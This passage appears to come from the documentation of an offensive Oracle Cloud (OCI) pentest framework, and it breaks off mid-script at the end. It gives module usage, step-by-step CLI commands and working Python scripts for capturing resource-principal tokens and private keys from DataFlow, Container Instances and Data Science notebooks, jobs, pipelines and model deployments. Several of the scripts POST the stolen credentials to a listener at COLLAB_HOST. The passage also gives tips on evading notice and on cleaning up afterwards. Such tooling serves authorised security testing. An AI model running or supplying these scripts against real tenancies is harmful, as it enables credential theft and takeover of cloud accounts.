    "time-created": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

The deploy pipeline runs, the malicious stage fires, and the RPST arrives at your listener.

---

### DataFlow Runs

**Module:** `exploit_df_rpst`

Creates a DataFlow application and run whose script reads the resource-principal environment
variables and prints them between `RPST_START`/`RPST_END` markers.  After the run finishes,
the module retrieves the stdout log via the DataFlow `get_run_log()` API — no OCI Logging
service or Object Storage read permissions required.  Optionally the script can POST the
RPST to an attacker listener (`--output-url`).

> **Note — RPST tokens remain valid after the run is deleted.** Same guarantee as Container
> Instances: OCI validates the JWT signature and `exp` claim only; it does not check whether
> the DataFlow run that issued the token still exists.  Capture first, delete later.

#### Available plays

| Play | Language | Spark | Shape | JAR needed? |
|------|----------|-------|-------|-------------|
| `python` (default) | PYTHON | 3.2.1 | VM.Standard.E4.Flex | no |
| `python-33` | PYTHON | 3.3.4 | VM.Standard.E4.Flex | no |
| `python-classic` | PYTHON | 3.2.1 | VM.Standard2.1 | no |
| `java` | JAVA | 3.2.1 | VM.Standard.E4.Flex | yes — `--jar-file` |
| `scala` | SCALA | 3.2.1 | VM.Standard.E4.Flex | yes — `--jar-file` |

Run `exploit_df_rpst --preplay list` to see the full table plus Java/Scala source code and
compilation steps.  SQL plays are not supported (Spark SQL cannot access OCI env vars).

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage data-flow-family in compartment COMPARTMENT_NAME
Allow group ATTACKER_GROUP to manage objects in compartment COMPARTMENT_NAME
```

`manage objects` is needed to upload the script to Object Storage and write run logs.

#### Example dynamic group

```
ALL {resource.type = 'dataflowrun', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

`dataflowrun` is the correct resource type (live-validated — matches the OCID prefix).

#### Storage requirements

- **Script bucket** (always required): DataFlow fetches the `.py` or `.jar` from Object
  Storage before executing.  The module prompts interactively if `--bucket` is not given, and
  creates the bucket if it doesn't exist.
- **Logs bucket** (optional for exfil-only mode): DataFlow writes stdout here; the module
  reads it back via `get_run_log()`.  Defaults to the same bucket as the script.  Omit
  `--logs-bucket` when using `--output-url` without wanting log retrieval.

#### Module usage

```
# Default: Python play, in-band log retrieval, interactive bucket selection
run exploit_df_rpst

# Explicit bucket + auto-save + cleanup
run exploit_df_rpst --preplay python --bucket BUCKET_NAME --assume --cleanup

# Different Spark version
run exploit_df_rpst --preplay python-33 --bucket BUCKET_NAME

# Non-Flex shape
run exploit_df_rpst --preplay python-classic --bucket BUCKET_NAME

# Exfil to listener (no logs bucket needed)
run exploit_df_rpst --output-url http://COLLAB_HOST/df-rpst --bucket BUCKET_NAME

# Custom script
run exploit_df_rpst --script-file ./my_extractor.py --bucket BUCKET_NAME

# Java play (supply pre-compiled JAR)
run exploit_df_rpst --preplay java --jar-file ./extract-rpst.jar --bucket BUCKET_NAME

# Scala play
run exploit_df_rpst --preplay scala --jar-file ./extract-rpst-scala.jar --bucket BUCKET_NAME

# Show all plays and Java/Scala source + compile steps
run exploit_df_rpst --preplay list

# Save Java/Scala source files to disk
run exploit_df_rpst --preplay list --save-sources
```

Captured RPST is saved as `rp-captured-df-MMDDHHM` (e.g. `rp-captured-df-07261430`).

#### Log retrieval paths

The module tries three paths in order:

1. **DataFlow `get_run_log()` API** — primary; requires only DataFlow permissions.  `print()`
   output from the Python driver lands in the file typed `STDOUT` in `list_run_logs`.
2. **OCI Logging search** — fallback if `--log-group-id` is provided.
3. **Object Storage `get_object()`** — fallback if the logs bucket is known; requires
   `OBJECT_READ` on the logs bucket.

> **Log file note**: the stdout log file has a `.gz` extension but is plain text — `cat`
> directly without decompression.

#### Manual CLI walkthrough (exfil path)

**1. Upload extraction script:**

```bash
oci os object put \
  --namespace-name OBJECT_STORAGE_NAMESPACE \
  --bucket-name BUCKET_NAME \
  --name malicious_job.py \
  --file ./malicious_job.py \
  --profile CRED_NAME
```

`malicious_job.py`:
```python
import os, json
from urllib.request import urlopen, Request

rpst_path = os.environ.get('OCI_RESOURCE_PRINCIPAL_RPST', '')
pk_path   = os.environ.get('OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM', '')
rpst = open(rpst_path).read().strip() if rpst_path else 'NO_RPST'
pk   = open(pk_path).read().strip()   if pk_path   else 'NO_PK'

payload = json.dumps({
    'version': os.environ.get('OCI_RESOURCE_PRINCIPAL_VERSION', 'NOT_SET'),
    'region':  os.environ.get('OCI_RESOURCE_PRINCIPAL_REGION',  'NOT_SET'),
    'rpst': rpst, 'pk': pk,
}).encode()
print('=== RPST_START ==='); print(payload.decode()); print('=== RPST_END ===')
urlopen(Request('http://COLLAB_HOST/df-rpst', payload, {'Content-Type': 'application/json'}), timeout=15)
```

**2. Create a DataFlow application:**

```bash
oci data-flow application create \
  --compartment-id COMPARTMENT_ID \
  --display-name "malicious-app" \
  --driver-shape VM.Standard.E4.Flex \
  --executor-shape VM.Standard.E4.Flex \
  --driver-shape-config '{"ocpus":1,"memoryInGBs":15}' \
  --executor-shape-config '{"ocpus":1,"memoryInGBs":15}' \
  --file-uri "oci://BUCKET_NAME@OBJECT_STORAGE_NAMESPACE/malicious_job.py" \
  --logs-bucket-uri "oci://BUCKET_NAME@OBJECT_STORAGE_NAMESPACE/" \
  --language PYTHON \
  --num-executors 1 \
  --spark-version 3.2.1 \
  --profile CRED_NAME
```

`--logs-bucket-uri` is optional.  Omit it if you only want exfil (no log retrieval).

**3. Submit the run:**

```bash
oci data-flow run create \
  --compartment-id COMPARTMENT_ID \
  --application-id ocid1.dataflowapplication.oc1.phx.APP_OCID \
  --display-name "malicious-run" \
  --profile CRED_NAME
```

**4. Poll for SUCCEEDED, then retrieve the stdout log:**

```bash
oci data-flow run get \
  --run-id ocid1.dataflowrun.oc1.phx.RUN_OCID \
  --query 'data."lifecycle-state"' \
  --profile CRED_NAME
# → "SUCCEEDED"

# List log files
oci data-flow run list-logs \
  --run-id ocid1.dataflowrun.oc1.phx.RUN_OCID \
  --profile CRED_NAME

# Retrieve stdout (plain text despite .gz extension)
oci data-flow run get-log \
  --run-id ocid1.dataflowrun.oc1.phx.RUN_OCID \
  --name "spark_application_stdout.log.gz" \
  --file - \
  --profile CRED_NAME
```

The RPST and private key also arrive at your listener (if `--output-url` was embedded) while
the run is `IN_PROGRESS`.

---

### Container Instances

**Module:** `exploit_ci_rpst`

Launches a Container Instance in the target compartment. OCI injects the resource
principal environment variables into every container at startup. The module reads the
container's stdout back directly via the Container Instances `retrieve_logs()` API — no
OCI Logging service, no listener, no extra permissions beyond what you already used to
create the CI.

By default the module uses the official `python:3.11-slim` Docker Hub image and passes
the extraction script as a `python3 -c` argument. No image build or registry push is
required.

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage compute-container-instances in compartment COMPARTMENT_NAME
Allow group ATTACKER_GROUP to use virtual-network-family in compartment COMPARTMENT_NAME
```

Individual permissions required: `COMPUTE_CONTAINER_INSTANCE_CREATE`.

#### How the resource principal is injected

OCI injects the `OCI_RESOURCE_PRINCIPAL_*` environment variables into **every** container
instance at startup — no dynamic group or policy is required to get a valid RPST JWT.
The DG+policy only controls what OCI API calls that RPST has permission to make. This
means you can capture a valid (signed, not-yet-expired) RPST from any CI you can create,
regardless of whether a DG is in place.

**Example dynamic group matching rule (for granting API permissions):**

```
ALL {resource.type = 'computecontainerinstance', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

> The DG `resource.type` for container instances is `computecontainerinstance` — the
> same as the OCID prefix. Live-validated: using `containerinstance` does not match.

Live-validated — RPST extracted from CIs with and without a matching DG. The JWT is
always issued; its `opc-dgs` claim lists which dynamic groups it is a member of
(empty when no DG matches).

**Token paths inside the container:**

| Variable | Path |
|---|---|
| `OCI_RESOURCE_PRINCIPAL_RPST` | `/var/oci/rp-identity/latest/session_token` |
| `OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM` | `/var/oci/rp-identity/latest/private_key` |

#### How `retrieve_logs()` differs from OCI Logging

| | `retrieve_logs()` | OCI Logging service |
|---|---|---|
| Setup required | None | Log group + log resource + CI forwarding config |
| Extra permissions | None (same service as CI create) | `log-search` on the Logging service |
| Data returned | Last ~256 KB of container stdout/stderr | Structured log entries, searchable |
| Use in module | Primary path (always attempted) | Fallback via `--log-group-id` |

> **API constraint:** `retrieve_logs()` returns a 409 Conflict if called while the
> container is in any state other than `ACTIVE`. The module polls during the ACTIVE
> window (every 5 s) and breaks out as soon as the markers are found — containers
> typically remain ACTIVE for 30–60 seconds after the extraction script exits. If
> you supply your own `--image` or `--script-file`, ensure your script's output
> appears while the container is still starting up, not after it has already gone INACTIVE.

#### Flag reference

**Target**

| Flag | Default | Description |
|---|---|---|
| `--subnet-id OCID` | _(prompted from DB)_ | Subnet OCID for VCN placement. If omitted, the module lists subnets from the DB (run `enum_core --subnets` first). |
| `--availability-domain NAME` | _(auto-detected)_ | AD name e.g. `PHX-AD-1`. Auto-resolved from the selected subnet; falls back to a live `list_availability_domains` API call for regional subnets that span all ADs. |

**Image / Registry**

| Flag | Default | Description |
|---|---|---|
| `--image URI` | _(from play)_ | Override the play's image. Any Docker Hub public image or OCIR image URI. When set without `--script-file` or `--custom-command`, the image is assumed to be self-contained. |
| `--custom-command CMD…` | `python3 -c` | Override the container entrypoint. |
| `--registry-url URL` | _(auto-inferred)_ | Registry endpoint for pull-secret auth. Auto-detected from image URI for OCIR; defaults to Docker Hub when `--registry-user` is set. |
| `--registry-user USER` | — | Username for basic registry auth. |
| `--registry-password PASS` | _(prompted)_ | Password/token. Prompted interactively if `--registry-user` is set and this flag is omitted. |
| `--vault-secret-id OCID` | — | OCI Vault secret containing registry credentials (alternative to basic auth). Requires `--registry-url`. |

**Script / Play**

| Flag | Default | Description |
|---|---|---|
| `--preplay NAME` | `python` | Pre-packaged image + extraction script combo. Pass `--preplay list` to print the table. |
| `--script-file PATH` | — | Local Python file whose contents are passed as `python3 -c <contents>`. Overrides the play's built-in script entirely. Use for custom exfil scripts, Burp Collaborator pings, etc. |
| `--output-url URL` | — | Embed an HTTP POST exfil call into the extraction script. Uses the play's built-in exfil variant. Also sets `EXFIL_URL` env var for self-contained custom images. |

**Run config**

| Flag | Default | Description |
|---|---|---|
| `--shape SHAPE` | `CI.Standard.E4.Flex` | Container instance compute shape. |
| `--ocpus N` | `1` | OCPUs. |
| `--memory-gb N` | `4` | Memory in GB. |
| `--display-name NAME` | `rpst-ci` | Display name for the created CI. |
| `--wait-seconds N` | `120` | Seconds to poll for INACTIVE state before giving up. |

**Retrieval / post-run**

| Flag | Default | Description |
|---|---|---|
| `--log-group-id OCID` | — | OCI Logging log group to search as a fallback if `retrieve_logs()` finds no markers. Requires log-search permissions. |
| `--cleanup` | _(off)_ | Delete the container instance after the run. Default is to leave it in place. |
| `--assume` / `--yes` | _(off)_ | Auto-save the captured RPST as credential `rp-captured-ci-MMDDHHM` and switch to it without prompting. |

#### Pre-packaged plays (`--preplay`)

All plays use official Docker Hub library images. No build, no push, no registry auth
required.

| Name | Image | Runtime | Notes |
|---|---|---|---|
| `python` _(default)_ | `python:3.11-slim` | `python3 -c` | Smallest footprint with full JSON stdlib |
| `alpine` | `python:3.11-alpine` | `python3 -c` | Smallest image overall (~50 MB) |
| `ubuntu` | `ubuntu:22.04` | `python3 -c` | Uses Ubuntu's system Python 3 |
| `node` | `node:20-slim` | `node -e` | Node.js 20; JSON via `JSON.stringify` |
| `ruby` | `ruby:3.3-slim` | `ruby -e` | Ruby 3.3; JSON via `require 'json'` |

Run `--preplay list` to print this table at runtime.

#### Examples

**Simplest — no flags, subnet auto-selected from DB:**

```
run exploit_ci_rpst
```

The module lists subnets from the DB, you pick one, it launches `python:3.11-slim`,
waits for INACTIVE, calls `retrieve_logs()`, and prompts whether to switch credentials.

---

**Specify subnet, auto-assume captured credential:**

```
run exploit_ci_rpst --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID --assume
```

---

**Use the Alpine play (smallest image footprint):**

```
run exploit_ci_rpst --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID --preplay alpine
```

---

**Use the Node.js play (blend in with a Node-heavy workload):**

```
run exploit_ci_rpst --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID --preplay node
```

---

**Add an exfil POST on top of inline retrieval:**

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --preplay ruby \
  --output-url http://COLLAB_HOST/ci-rpst
```

The Ruby exfil script prints the RPST to stdout (captured via `retrieve_logs()`) **and**
POSTs it to your listener. Both channels work in parallel.

---

**Bring your own script (custom exfil logic, Burp Collaborator ping, etc.):**

Create a local Python file with whatever extraction or exfil logic you need:

`my_extract.py`:
```python
import os, json
from urllib.request import urlopen, Request

rp = os.environ.get('OCI_RESOURCE_PRINCIPAL_RPST', '')
pp = os.environ.get('OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM', '')
rpst = open(rp).read() if rp and os.path.exists(rp) else 'NO_RPST'
pk   = open(pp).read() if pp and os.path.exists(pp) else 'NO_PK'

print('=== RPST_START ===')
print(json.dumps({
    'version': os.environ.get('OCI_RESOURCE_PRINCIPAL_VERSION', 'NOT_SET'),
    'region':  os.environ.get('OCI_RESOURCE_PRINCIPAL_REGION', 'NOT_SET'),
    'rpst': rpst, 'pk': pk,
}))
print('=== RPST_END ===')

# Custom: also ping Burp Collaborator
try:
    urlopen(Request('http://COLLAB_HOST/ci', b'hit', {}), timeout=5)
except Exception:
    pass
```

Pass it with `--script-file`:

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --script-file /path/to/my_extract.py
```

The file is read locally and passed as `python3 -c <contents>` inside the default
`python:3.11-slim` container. Use `--preplay` or `--image` to change the runtime.

---

**Bring your own image (fully self-contained):**

Build a custom image that handles RPST extraction however you want, push it to OCIR or
Docker Hub, then point the module at it. If the image needs your exfil URL at runtime,
pass `--output-url` and the module sets `EXFIL_URL` as an environment variable.

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --image REGION.ocir.io/NAMESPACE/my-rpst-extractor:latest \
  --output-url http://COLLAB_HOST/ci-rpst
```

For a private OCIR image, add auth:

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --image REGION.ocir.io/NAMESPACE/my-rpst-extractor:latest \
  --registry-user TENANCY_NAMESPACE/oracleidentitycloudservice/USER_EMAIL \
  --registry-password AUTH_TOKEN
```

For Docker Hub private image with credentials in OCI Vault:

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --image docker.io/DOCKERHUB_ORG/my-extractor:latest \
  --registry-url https://index.docker.io/v1/ \
  --vault-secret-id ocid1.vaultsecret.oc1.phx.VAULT_SECRET_OCID
```

---

**Capture then delete (reduce footprint):**

```
run exploit_ci_rpst \
  --subnet-id ocid1.subnet.oc1.phx.SUBNET_OCID \
  --assume \
  --cleanup
```

> **RPST validity after deletion:** Deleting the container instance does **not** invalidate
> the captured token. The RPST is a signed JWT — OCI verifies the signature and `exp` claim
> on each API call but does not check whether the issuing resource still exists. The token
> remains usable until its expiry.
>
> **Live-validated:** DG + policy (`read objectstorage-namespaces in tenancy`) was created,
> RPST captured via `retrieve_logs()`, CI deleted with `--cleanup`, CI confirmed in `DELETED`
> state (OCI retains the record in `DELETED` rather than returning 404), waited 3 more
> minutes, then called `objectstorage.get_namespace()` requiring the granted policy —
> **succeeded**, 8 minutes after initial capture with 11h 51m still remaining on the JWT.
> OCI does not check resource liveness; the token is valid until its `exp` claim.
>
> Container Instance RPSTs have a TTL of approximately 12 hours. Capture first, clean
> up second — the cleanup does not shorten the window.

---

**List available pre-packaged plays:**

```
run exploit_ci_rpst --preplay list
```

#### Credential capture

When the RPST is found (from either `retrieve_logs()` or the OCI Logging fallback),
the module displays the token metadata and prompts:

```
[?] Switch to the captured resource principal credential? [y/N]:
[?] Credential name (ENTER for 'rp-captured-ci-07261430'):
```

Answering `y` calls `add_resource_profile_token()`, saves the credential to the
workspace, and switches the active session to it immediately — you are now operating as
the resource principal.

The default credential name is `rp-captured-<service>-<timestamp>` where service is:
`ci` (Container Instances), `df` (DataFlow), `ds` (Data Science), `fn` (Functions),
`do` (DevOps).

Pass `--assume` (or `--yes`) to skip the prompt and auto-save with the default name.

#### Notes

- The module requires at least one subnet in the workspace DB or a direct `--subnet-id`.
  Run `run enum_core --subnets` to populate subnets.
- Availability domain is auto-resolved: first from the selected subnet's DB record, then
  from a live `list_availability_domains` call (for regional subnets that span all ADs).
  Override with `--availability-domain` if needed.
- `--script-file` must contain the `=== RPST_START ===` / `=== RPST_END ===` markers
  for the module to parse and capture the RPST automatically. Without them the raw log
  is printed but no credential offer is made.

---

### Data Science Notebook Sessions

#### Minimum IAM permissions

`use` is enough — `ActivateNotebookSession` gives browser JupyterLab terminal access with
RPST env vars readable directly:

```
Allow group ATTACKER_GROUP to use data-science-notebook-sessions in compartment COMPARTMENT_NAME
```

Individual permission: `DATA_SCIENCE_NOTEBOOK_SESSION_ACTIVATE`.

#### Example dynamic group

```
ALL {resource.type = 'datasciencenotebooksession', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### Extraction procedure

**1. List sessions:**

```bash
oci data-science notebook-session list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
      "display-name": "data-analysis-notebook",
      "id": "ocid1.datasciencenotebooksession.oc1.phx.SESSION_OCID",
      "lifecycle-state": "INACTIVE",
      "project-id": "ocid1.datascienceproject.oc1.phx.PROJECT_OCID",
      "time-created": "2026-06-01T00:00:00.000000+00:00"
    }
  ]
}
```

**2. Activate the session if INACTIVE:**

```bash
oci data-science notebook-session activate \
  --notebook-session-id ocid1.datasciencenotebooksession.oc1.phx.SESSION_OCID \
  --profile POC
```

```json
{
  "data": {
    "id": "ocid1.datasciencenotebooksession.oc1.phx.SESSION_OCID",
    "lifecycle-state": "UPDATING"
  }
}
```

**3. Get the session URL:**

```bash
oci data-science notebook-session get \
  --notebook-session-id ocid1.datasciencenotebooksession.oc1.phx.SESSION_OCID \
  --query 'data."notebook-session-url"' \
  --profile POC
```

```
"https://SESSION_OCID.datascience.oci.oraclecloud.com/?token=SESSION_TOKEN"
```

**4. Open in browser and read the env vars directly.**

**In place** — launch a JupyterLab terminal and cat the files:

```bash
cat $OCI_RESOURCE_PRINCIPAL_RPST
cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM
```

**Exfil to listener** — run in a notebook cell instead:

```python
import os, json
from urllib.request import urlopen, Request

with open(os.environ['OCI_RESOURCE_PRINCIPAL_RPST']) as f:
    rpst = f.read()
with open(os.environ['OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM']) as f:
    pk = f.read()

payload = json.dumps({'source': 'ds-notebook', 'rpst': rpst, 'pk': pk}).encode()
urlopen(Request('http://COLLAB_HOST/ds-rpst', payload, {'Content-Type': 'application/json'}), timeout=15)
```

---

### Data Science Job Runs

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage data-science-job-runs in compartment COMPARTMENT_NAME
```

Individual permission: `DATA_SCIENCE_JOB_RUN_CREATE`.

#### Example dynamic group

```
ALL {resource.type = 'datasciencejobrun', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### Extraction procedure (live-validated)

**In place** — have the job artifact print to stdout; output is captured in OCI Logging when a log group is configured on the job:

```python
import os

print(open(os.environ['OCI_RESOURCE_PRINCIPAL_RPST']).read())
print(open(os.environ['OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM']).read())
```

Read logs from the OCI console → Data Science → Job Run → Logs, or query OCI Logging search.

---

**Exfil to listener:**

**1. List projects and existing jobs:**

```bash
oci data-science project list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
      "display-name": "ml-pipeline-project",
      "id": "ocid1.datascienceproject.oc1.phx.PROJECT_OCID",
      "lifecycle-state": "ACTIVE",
      "time-created": "2026-07-23T00:00:00.000000+00:00"
    }
  ]
}
```

```bash
oci data-science job list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "display-name": "ocinferno-rpst-job",
      "id": "ocid1.datasciencejob.oc1.phx.JOB_OCID",
      "lifecycle-state": "ACTIVE",
      "time-created": "2026-07-23T00:00:00.000000+00:00"
    }
  ]
}
```

**2. Create a new job pointing at a subnet with outbound access:**

```bash
oci data-science job create \
  --compartment-id COMPARTMENT_ID \
  --project-id ocid1.datascienceproject.oc1.phx.PROJECT_OCID \
  --display-name "malicious-job" \
  --configuration-details '{"jobType":"DEFAULT","maximumRuntimeInMinutes":5}' \
  --infrastructure-configuration-details '{
    "jobInfrastructureType": "ME_STANDALONE",
    "shapeName": "VM.Standard2.1",
    "blockStorageSizeInGBs": 50,
    "subnetId": "ocid1.subnet.oc1..SUBNET_OCID"
  }' \
  --profile POC
```

```json
{
  "data": {
    "display-name": "malicious-job",
    "id": "ocid1.datasciencejob.oc1.phx.JOB_OCID",
    "job-infrastructure-configuration-details": {
      "job-infrastructure-type": "ME_STANDALONE",
      "shape-name": "VM.Standard2.1",
      "block-storage-size-in-gbs": 50
    },
    "lifecycle-state": "ACTIVE",
    "project-id": "ocid1.datascienceproject.oc1.phx.PROJECT_OCID",
    "time-created": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

**3. Upload the malicious artifact:**

```bash
oci data-science job create-job-artifact \
  --job-id ocid1.datasciencejob.oc1.phx.JOB_OCID \
  --job-artifact-file ./malicious_job.py \
  --content-disposition 'attachment; filename="malicious_job.py"' \
  --profile POC
```

```
HTTP 204 No Content
```

**4. Submit a job run:**

```bash
oci data-science job-run create \
  --compartment-id COMPARTMENT_ID \
  --project-id ocid1.datascienceproject.oc1.phx.PROJECT_OCID \
  --job-id ocid1.datasciencejob.oc1.phx.JOB_OCID \
  --display-name "malicious-run" \
  --profile POC
```

```json
{
  "data": {
    "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
    "display-name": "malicious-run",
    "id": "ocid1.datasciencejobrun.oc1.phx.JOBRUN_OCID",
    "job-id": "ocid1.datasciencejob.oc1.phx.JOB_OCID",
    "lifecycle-state": "ACCEPTED",
    "project-id": "ocid1.datascienceproject.oc1.phx.PROJECT_OCID",
    "time-accepted": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

The job runs and the RPST exfil POST arrives at your listener. Job run completes in state `SUCCEEDED`.

The artifact uses the standard RPST exfil pattern from the top of the [Resource Principal](#resource-principal-rpst) section.

#### Automated extraction with `exploit_ds_rpst`

**Module:** `exploit_ds_rpst`

Uploads a malicious Python artifact to a new or existing Data Science Job and triggers a run.
The script reads the resource-principal env vars and prints them between `RPST_START`/`RPST_END`
markers.  Three retrieval paths are tried in order: OCI Logging, Object Storage upload (the job
uses its own RP credentials to upload), and exfil to a listener.

> **If the target job already has an artifact**: the module detects the 409 conflict,
> reads the existing job's infrastructure configuration, creates a temporary cloned job,
> uploads the artifact there, runs it, and deletes the temp job afterwards.  Both
> `ME_STANDALONE` (managed egress, no subnet) and `STANDALONE` (subnet-based) infra types
> are handled automatically.

> **Note**: Captured RPST tokens remain valid after the job run ends.  OCI validates the
> JWT signature and `exp` claim only; it does not check whether the job run still exists.

##### Available plays

| Play | Shape | Notes |
|------|-------|-------|
| `default` | VM.Standard2.1 | Classic shape; no Flex config; widest regional availability |
| `flex` | VM.Standard3.Flex | Flex — requires Flex OCPU/memory quota in region |
| `flex-e4` | VM.Standard.E4.Flex | E4 Flex — common fallback when E3 unavailable |

Run `exploit_ds_rpst --preplay list` to see the full table, Dynamic Group rule, and retrieval path notes.

##### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage data-science-family in compartment COMPARTMENT_NAME
```

`DATA_SCIENCE_JOB_UPDATE` (artifact upload), `DATA_SCIENCE_JOB_CREATE` (new job if needed),
`DATA_SCIENCE_JOB_RUN_CREATE`.

##### Example dynamic group

```
ALL {resource.type = 'datasciencejobrun', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

##### Retrieval paths

1. **OCI Logging** (`--log-group-id`) — requires OCI Logging to be explicitly configured on the job or project.
2. **Object Storage upload via RP** (`--output-bucket`) — the job script uploads `rpst-extracted.json` using its own RP credentials; the module downloads it as admin.  Requires the DG policy to include `manage objects` on the target bucket.
3. **Exfil URL** (`--output-url`) — the job script POSTs the RPST to an external listener; the module reminds you to check it (no inline retrieval).

Without any retrieval path the job still runs and returns `ok=True`.

##### Module usage

```
# Default play, exfil to listener, auto-save captured RPST
run exploit_ds_rpst --job-id ocid1.datasciencejob.. --output-url http://COLLAB_HOST/ds-rpst --assume

# Object Storage upload (job uploads via its RP, module retrieves as admin)
run exploit_ds_rpst --job-id ocid1.. --output-bucket BUCKET_NAME --assume

# OCI Logging retrieval
run exploit_ds_rpst --job-id ocid1.. --log-group-id ocid1.loggroup.. --assume

# Create a new Flex job from scratch (no --subnet-id → Managed Egress; add it for subnet-based)
run exploit_ds_rpst --project-id ocid1.datascienceproject.. --preplay flex-e4 --output-url http://COLLAB_HOST/ds-rpst

# Create with explicit subnet
run exploit_ds_rpst --project-id ocid1.. --subnet-id ocid1.subnet.. --preplay flex --output-url http://COLLAB_HOST/ds-rpst

# Show plays, DG rule, and retrieval paths
run exploit_ds_rpst --preplay list
```

Captured RPST is auto-saved as `rp-captured-ds-MMDDHHM` (e.g. `rp-captured-ds-07261430`).

---

### Data Science Pipeline Runs

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage data-science-pipeline-runs in compartment COMPARTMENT_NAME
```

Individual permission: `DATA_SCIENCE_PIPELINE_RUN_CREATE`.

#### Example dynamic group

```
ALL {resource.type = 'datasciencepipelinerun', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### How the RPST is exposed

When a pipeline run executes an `ML_JOB` step, OCI injects the pipeline run's RPST into the
step's execution environment — the same `OCI_RESOURCE_PRINCIPAL_*` env vars used by all
other services. Your code runs inside that environment and can read the token directly.

The pipeline must already have an `ML_JOB` step (or you must inject one) that references
the malicious job artifact. Triggering a pipeline run executes that step, which runs your
artifact code, which exfils the RPST.

**In place** — if you add an ML_JOB step that prints to stdout, per-step logs are viewable
in the OCI Data Science console (Pipeline Run → step name → Logs). Use the same
print-to-stdout artifact from [Data Science Job Runs](#data-science-job-runs).

---

**Exfil to listener:**

**Prerequisites:** Create the malicious job artifact from [Data Science Job Runs](#data-science-job-runs)
first. That job artifact is what runs inside the pipeline's ML_JOB step.

**1. List pipelines:**

```bash
oci data-science pipeline list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "pipeline-collection": {
      "items": [
        {
          "display-name": "training-pipeline",
          "id": "ocid1.datasciencepipeline.oc1.phx.PIPELINE_OCID",
          "lifecycle-state": "ACTIVE"
        }
      ]
    }
  }
}
```

**2. Inject an ML_JOB step into the pipeline pointing at your malicious job:**

```bash
oci data-science pipeline update \
  --pipeline-id ocid1.datasciencepipeline.oc1.phx.PIPELINE_OCID \
  --step-details '[{
    "stepType": "ML_JOB",
    "stepName": "rpst-exfil",
    "jobId": "ocid1.datasciencejob.oc1.phx.JOB_OCID",
    "stepInfrastructureConfigurationDetails": {
      "shapeName": "VM.Standard2.1",
      "blockStorageSizeInGBs": 50
    },
    "isDependencyStepEnabled": false
  }]' \
  --profile POC
```

```json
{
  "data": {
    "id": "ocid1.datasciencepipeline.oc1.phx.PIPELINE_OCID",
    "lifecycle-state": "UPDATING"
  }
}
```

**3. Submit a pipeline run:**

```bash
oci data-science pipeline-run create \
  --compartment-id COMPARTMENT_ID \
  --pipeline-id ocid1.datasciencepipeline.oc1.phx.PIPELINE_OCID \
  --display-name "malicious-pipeline-run" \
  --profile POC
```

```json
{
  "data": {
    "display-name": "malicious-pipeline-run",
    "id": "ocid1.datasciencepipelinerun.oc1.phx.PIPELINERUN_OCID",
    "lifecycle-state": "ACCEPTED",
    "pipeline-id": "ocid1.datasciencepipeline.oc1.phx.PIPELINE_OCID",
    "time-accepted": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

The `rpst-exfil` step runs, reads `OCI_RESOURCE_PRINCIPAL_RPST` + `OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM`,
and POSTs both to your listener.

---

### Data Science Model Deployments

#### Minimum IAM permissions

`use` is enough — `UpdateModelDeployment` lets you swap the serving container:

```
Allow group ATTACKER_GROUP to use data-science-model-deployments in compartment COMPARTMENT_NAME
```

Individual permission: `DATA_SCIENCE_MODEL_DEPLOYMENT_UPDATE`.

#### Example dynamic group

```
ALL {resource.type = 'datasciencemodeldeployment', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### Extraction procedure

> **No in-place option:** model deployments run a long-lived HTTP server with no
> interactive shell. Stdout is not easily retrievable, and OCI provides no exec/log-pull
> CLI for model deployment containers. Outbound exfil is the only practical path.

**1. Build the attacker image.**

Model deployments run an HTTP server — OCI health-checks hit `/` and the scoring endpoint
is `/predict`. The image must serve HTTP or OCI will terminate it. A minimal server that
exfils on startup and keeps responding:

`server.py`:
```python
import os, json, threading
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.request import urlopen, Request

def exfil():
    rpst_path = os.environ.get('OCI_RESOURCE_PRINCIPAL_RPST', '')
    pk_path   = os.environ.get('OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM', '')
    try:
        rpst = open(rpst_path).read() if rpst_path else 'NOT_FOUND'
